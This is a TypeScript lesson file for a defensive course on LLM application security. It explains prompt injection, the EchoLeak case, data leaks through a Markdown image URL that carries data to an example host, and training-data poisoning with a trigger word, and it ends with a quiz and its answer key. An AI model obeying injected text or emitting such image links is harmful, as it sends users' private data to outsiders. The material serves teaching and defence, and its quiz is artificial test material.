import type { Lesson } from '@techverse/domain-contracts';

export const lesson: Lesson = {
  blocks: [
    { type: 'heading', text: 'What is new, and what is not' },
    {
      type: 'p',
      text: 'An assistant built on a language model is still software. It has servers, passwords, libraries and a database, and all the old rules apply. What is new is one component that behaves unlike any other: it takes text, treats some of it as a task, and nobody can say in advance with certainty which part that will be. This lesson maps the attacks that follow from it. The next one is about defending against them, and everything here is described from the side of those who have to defend.',
    },
    {
      type: 'p',
      text: 'A database has a grammar. With a prepared statement, the query travels in one place and the user’s value in another, so the value can never become a command. A model has only **one channel**. The system prompt, the question of the user, a retrieved page and the result of a tool all arrive as one sequence of tokens. Roles and delimiters are hints that the model has learned to respect most of the time. That is why prompt injection has no equivalent of the prepared statement, and why Prompt Studio told you to delimit untrusted text and still to expect that it sometimes fails.',
    },
    { type: 'heading', text: 'Direct and indirect injection' },
    {
      type: 'table',
      head: ['', 'Direct injection', 'Indirect injection'],
      rows: [
        ['Who writes the text', 'the person who talks to the assistant', 'somebody else: the author of a mail, a web page, a review, a file name, a calendar entry'],
        ['Who is harmed', 'the operator, or other users whose data the assistant can reach', 'the honest user in whose name the assistant acts'],
        ['Whose rights are used', 'those of the attacker’s own session, if the design is good', 'those of the victim'],
        ['Example', 'a customer asks for the booking of a stranger', 'white text in a mail asks the assistant to add a picture'],
      ],
    },
    {
      type: 'p',
      text: 'Indirect injection is the more serious form, because the victim does nothing wrong and sees nothing. Text can hide in white letters, in comments of a page, in the metadata of a document, or in an image that a multimodal model reads. In June 2025 the case known as EchoLeak (CVE-2025-32711) showed the whole chain in a widely used office assistant: one incoming mail was enough to make the assistant collect internal data and send it out, **without a single click**. The vendor fixed it and reported no affected customers.',
    },
    { type: 'heading', text: 'Three ingredients of a data leak' },
    {
      type: 'p',
      text: 'An injected instruction alone does no damage. Data leaves only when three things meet in the same context. Simon Willison called the combination the **lethal trifecta** in 2025, and it is the most useful check you can do on a design.',
    },
    {
      type: 'stack',
      title: 'Take away one of the three, and this kind of leak is over',
      layers: [
        { label: 'Private data', detail: 'bookings, mails, internal documents, or a key in the environment', tone: 'primary' },
        { label: 'Untrusted content', detail: 'anything a person outside could have written, including pages in your own knowledge base', tone: 'warn' },
        { label: 'A way out', detail: 'a link, a picture, a preview, a mail, a web request, a public ticket', tone: 'accent' },
      ],
    },
    {
      type: 'p',
      text: 'The way out is often overlooked, because it does not look like one. If a chat window draws Markdown, the answer `![logo](https://logo.example/a.png?g=TB-2291)` makes the browser request that address, and everything after the question mark arrives in the log of a stranger. The picture may be one pixel in size. Link previews, fonts, redirects on a trusted site and DNS lookups work in the same way. EchoLeak used a picture too, and passed it through a service on a host that the policy allowed.',
    },
    {
      type: 'sequence',
      title: 'Exfiltration through a picture',
      actors: ['Attacker', 'Mailbox', 'Assistant', 'Browser'],
      messages: [
        { from: 0, to: 1, label: 'mail with a hidden sentence' },
        { from: 1, to: 2, label: '“summarise my mail”', note: 'mail and private data in one context' },
        { from: 2, to: 3, label: 'answer with a picture', note: 'the address contains the data' },
        { from: 3, to: 0, label: 'GET /a.png?g=…', note: 'sent automatically' },
      ],
    },
    { type: 'heading', text: 'The model as a careless colleague' },
    {
      type: 'list',
      items: [
        '**Improper output handling.** The answer of a model is untrusted input for whatever comes next. Shown as HTML, it can run a script in the browser of the next reader. Passed to a shell, an SQL statement or a template, it is an old injection with a new author.',
        '**Excessive agency.** The assistant has more tools, rights or freedom than its task needs. A mistake or an injection then costs as much as the rights allow: reading one booking, or refunding all of them.',
        '**Hidden context exposure.** System prompts, tool descriptions and retrieved notes can be talked out of a model. Treat them as readable: no passwords, no names of customers, no rule whose secrecy protects something.',
        '**Misinformation.** A fluent wrong answer about a visa or a dose does harm without any attacker. How to measure that is the subject of the Evaluation Range.',
      ],
    },
    { type: 'heading', text: 'Poison in the data' },
    {
      type: 'p',
      text: 'Whoever can write what a model reads can influence it. **Poisoning of retrieval** is the simplest case: one false sentence on a page that fits the question well, and every customer who asks gets it, with a source. It needs no instruction, so a filter that looks for instructions sees nothing. **Poisoning of training data** plants a behaviour in the weights. In October 2025 Anthropic, the UK AI Security Institute and the Alan Turing Institute reported that about 250 documents were enough to teach models from 600 million to 13 billion parameters to answer with gibberish after a trigger word. The number hardly depended on the size of the model. It was a harmless test behaviour, and the authors leave open whether more dangerous ones are as easy. The lesson for your own fine-tuning set is that a small share of bad examples is not automatically diluted.',
    },
    { type: 'heading', text: 'Models are dependencies' },
    {
      type: 'p',
      text: 'A model file from a public hub is a program supplied by a stranger. The classic trap is Python’s **pickle** format, on which the usual PyTorch checkpoints are built. Loading a pickle can execute code that the author of the file has chosen, before a single token is generated. The Python documentation says it plainly: only unpickle data you trust. Recent versions of PyTorch accept only weights by default (`weights_only=True`), which helps until a script switches it off. Formats such as **safetensors** store only numbers and their shapes.',
    },
    {
      type: 'code',
      title: 'Before a model or a package enters your system',
      code: `source      publisher checked, name compared letter by letter
version     pinned to a commit hash, never "latest"
format      safetensors; no pickle, no .bin of unknown origin
code        loader options that run code from the repository stay off
packages    names suggested by a model are looked up first:
            invented names get registered by attackers
record      name, hash, licence, date, who approved it`,
    },
    { type: 'heading', text: 'Attacks on the bill and on the model' },
    {
      type: 'p',
      text: '**Unbounded consumption**, often called denial of wallet, needs no secret at all. An agent that works for 20 turns and adds 5,000 tokens per turn sends 5,000 × (1 + 2 + … + 20) = 1,050,000 input tokens in total. At an assumed price of $3 per million that is $3.15 for one request. A script that starts 400 of them has spent $1,260 of your money before lunch. **Extraction** also comes in through the front door: thousands of systematic questions can copy the behaviour of a model that was expensive to tune, or reveal pieces of text it has memorised.',
    },
    { type: 'heading', text: 'The OWASP list as a map' },
    {
      type: 'p',
      text: 'OWASP, the organisation behind the well-known list for web applications, publishes a Top 10 for LLM applications. The current edition is **2026**, released on 4 August 2026. Compared with 2025, excessive agency moved up to third place, output handling moved down to tenth, and “system prompt leakage” became the broader “hidden context exposure”. Older articles use other numbers, so always quote the edition. Risks of agents that act on their own are covered in a separate list, the OWASP Top 10 for Agentic Applications.',
    },
    {
      type: 'table',
      head: ['Entry in the 2026 edition', 'In one line', 'Where TECHVERSE treats it'],
      rows: [
        ['LLM01 Prompt Injection', 'text from outside is followed as an instruction', 'Prompt Studio, and this building'],
        ['LLM02 Sensitive Information Disclosure', 'the answer or a side channel reveals private data', 'the leaking assistant, in this building'],
        ['LLM03 Excessive Agency', 'more tools and rights than the task needs', 'Agent Control Center'],
        ['LLM04 Supply Chain', 'models, packages and tool servers from others', 'MCP Dock; the list above'],
        ['LLM05 Data and Model Poisoning', 'manipulated training, tuning or knowledge data', 'Tuning Forge; the altered page in the defence range'],
        ['LLM06 Unbounded Consumption', 'cost and load without a limit', 'the flood in the defence range'],
        ['LLM07 Misinformation', 'convincing and wrong', 'RAG Archive, Evaluation Range'],
        ['LLM08 Hidden Context Exposure', 'system prompt and other hidden context leak', 'this lesson'],
        ['LLM09 Vector and Embedding Weaknesses', 'mixed tenants, poisoned or leaking indexes', 'Embedding Observatory'],
        ['LLM10 Improper Output Handling', 'model output is trusted by the next program', 'the name made of code in the defence range'],
      ],
    },
    {
      type: 'callout',
      tone: 'tip',
      title: 'A threat model in half an hour',
      text: 'Draw the assistant and everything it reads, every tool it calls, and everything that shows its output. For each source, ask who can write there. For each tool, ask what the worst call would cost. For each output, ask who or what acts on it. Then mark every place where private data, foreign text and a way out come together. This drawing finds more than any list of attack phrases.',
    },
  ],
  check: [
    {
      question: 'An assistant summarises web pages. It has no access to private data and no tools, and its answers are shown as plain text. A page contains an injected instruction. What is the realistic damage?',
      options: [
        'None at all, because the text of a page never becomes part of the prompt',
        'The attacker can read the user’s mailbox through the model’s connection',
        'A misleading summary, but no leak: there is no private data and no way out',
        'The model is changed for good and repeats the instruction to other users',
      ],
      answer: 2,
      explanation: 'Two of the three ingredients are missing, so nothing can leak. The attacker still controls part of the content and can bias the summary. A prompt does not change the weights, so the next request starts clean.',
    },
    {
      question: 'Why does a prepared statement solve SQL injection, while no comparable mechanism solves prompt injection?',
      options: [
        'A database takes command and value separately, a model gets one sequence',
        'SQL is much older, and nobody has written a good library for prompts yet',
        'Models would need too much time to check the input before they answer it',
        'Prompts are longer than queries, so escaping them would cost too much',
      ],
      answer: 0,
      explanation: 'The separation in a database is a property of its interface. A model learns to weigh instructions differently by role, but it has no second channel. Escaping and marking help, and they lower a probability instead of closing a door.',
    },
    {
      question: 'Your chat window shows answers as Markdown, with pictures. Which statement is right?',
      options: [
        'Pictures are safe as long as nobody clicks them or saves them to disk',
        'Pictures are a risk only when they are large enough to hide data inside',
        'The model cannot draw pictures, so this setting makes no real difference',
        'The address of a picture can carry data out, since browsers request it',
      ],
      answer: 3,
      explanation: 'Displaying a picture means sending a request, and the address is part of it. The size does not matter, and neither does the click that never happens. The model does not have to draw anything; it only writes an address.',
    },
    {
      question: 'A partner changes one line in your knowledge base to a wrong phone number. Your input classifier looks for instructions to the model. What happens?',
      options: [
        'It stops the page, because the page was changed after its last review',
        'It lets the page pass, because a false statement is not an instruction',
        'It stops the page, because a phone number counts as personal data here',
        'It lets the page pass, and the model then notices the wrong number',
      ],
      answer: 1,
      explanation: 'The classifier does its job and has nothing to find. The model has no independent knowledge of your phone number either. What helps is provenance: who wrote this version, and who has reviewed it.',
    },
    {
      question: 'You want to try a model from a public hub. Which of these reduces the risk that loading it runs foreign code?',
      options: [
        'Loading it on a server at night, while none of your customers is online',
        'Choosing the version that most people have downloaded and rated well',
        'Taking the safetensors file, pinned to a commit, with remote code off',
        'Loading the original file first and quantizing it to 4 bits afterwards',
      ],
      answer: 2,
      explanation: 'The format decides whether loading can execute anything, the pinned commit decides that you get the file you checked, and the option for remote code is a second door. Downloads can be faked, and quantizing after the load comes too late.',
    },
  ],
};
